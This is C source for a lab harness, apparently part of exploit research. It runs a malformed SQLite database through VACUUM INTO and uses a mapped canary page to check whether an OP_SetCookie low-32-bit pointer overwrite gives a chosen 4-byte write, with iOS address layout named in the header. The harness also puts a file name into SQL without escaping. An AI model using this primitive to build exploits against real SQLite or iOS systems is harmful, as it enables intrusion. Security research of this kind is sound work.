/*
 * sim_pivot.c - lab driver for the two-step OP_SetCookie pivot (vdbe-rop).
 *
 * Same VACUUM semantics as sim_rop.c, plus a "canary" page mapped at a chosen
 * LOW 32-bit address inside the same 4 GiB window as the heap (as on iOS,
 * where the shared cache at 0x19e790000 and the heap at 0x1_6f... share the
 * upper 32 bits = 1).  A low32-only overwrite of MemPage.aData can then point
 * at this page, and a second OP_SetCookie writes 4 chosen bytes there.
 *
 * env XZ_PIVOT_LOW  : low 32 bits of the canary page (hex, e.g. 40000000)
 * env NB_SETCOOKIE : trace SetCookie calls (same as sim_rop)
 *
 * usage: sim_pivot run <malformed.db> <out.db>
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <sys/mman.h>
#include "sqlite3.h"
#include <signal.h>
#include <execinfo.h>
#include <ucontext.h>

static volatile uint32_t *g_canary = 0;

static void nb_segv(int sig, siginfo_t *si, void *uc){
  void *bt[32]; int n;
  fprintf(stderr,"NBSEGV sig=%d addr=%p rip=%p\n", sig, si?si->si_addr:0,
          (void*)((ucontext_t*)uc)->uc_mcontext.gregs[REG_RIP]);
  if( g_canary ) fprintf(stderr,"XZ_PIVOT_AFTER_SEGV=%08x\n", *g_canary);
  n = backtrace(bt, 32); backtrace_symbols_fd(bt, n, 2);
  _exit(139);
}
static void nb_install(void){
  struct sigaction sa; memset(&sa,0,sizeof(sa));
  sa.sa_sigaction = nb_segv; sa.sa_flags = SA_SIGINFO;
  sigaction(SIGSEGV,&sa,0); sigaction(SIGBUS,&sa,0);
}

unsigned char xz_fake_leaf[4096] __attribute__((used));

int main(int argc, char **argv) {
  sqlite3 *db = 0;
  char sql[2048];
  char *err = 0;
  int rc;
  const char *low;
  void *probe;
  uintptr_t base;
  nb_install();
  if (argc < 4 || strcmp(argv[1], "run") != 0) {
    fprintf(stderr, "usage: %s run <db> <out>\n", argv[0]);
    return 1;
  }
  low = getenv("XZ_PIVOT_LOW");
  if (low && low[0]) {
    /* Map 0x4000 bytes at (same high32 as mmap region) | low - 0x1000. */
    probe = mmap(NULL, 0x1000, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
    if (probe == MAP_FAILED) { perror("probe mmap"); return 1; }
    base = (((uintptr_t)probe & ~(uintptr_t)0xffffffffULL)
            | (uintptr_t)(strtoull(low, 0, 16) - 0x1000));
    munmap(probe, 0x1000);
    void *m = mmap((void*)base, 0x4000, PROT_READ|PROT_WRITE,
                   MAP_PRIVATE|MAP_ANONYMOUS|MAP_FIXED, -1, 0);
    if (m == MAP_FAILED) { perror("canary mmap"); return 1; }
    g_canary = (volatile uint32_t *)(base + 0x1000);
    *g_canary = 0x11111111u;
    fprintf(stderr,"XZ_PIVOT_CANARY=%p low=%08x\n", (void*)g_canary,
            (unsigned)(uintptr_t)g_canary);
  }
  fprintf(stderr,"XZ_FAKE_LEAF_ADDR=%p\n", (void *)xz_fake_leaf);
  rc = sqlite3_open_v2(argv[2], &db, SQLITE_OPEN_READONLY, 0);
  if (rc != SQLITE_OK) {
    fprintf(stderr, "open(%s) rc=%d: %s\n", argv[2], rc,
            db ? sqlite3_errmsg(db) : "(no db)");
    return 2;
  }
  remove(argv[3]);
  snprintf(sql, sizeof(sql), "VACUUM main INTO '%s'", argv[3]);
  rc = sqlite3_exec(db, sql, 0, 0, &err);
  printf("VACUUM main INTO '%s': rc=%d extended=%d err=%s\n",
         argv[3], rc, sqlite3_extended_errcode(db), err ? err : "(none)");
  sqlite3_free(err);
  sqlite3_close(db);
  if( g_canary ) fprintf(stderr,"XZ_PIVOT_VALUE=%08x\n", *g_canary);
  return rc == SQLITE_OK ? 0 : 3;
}
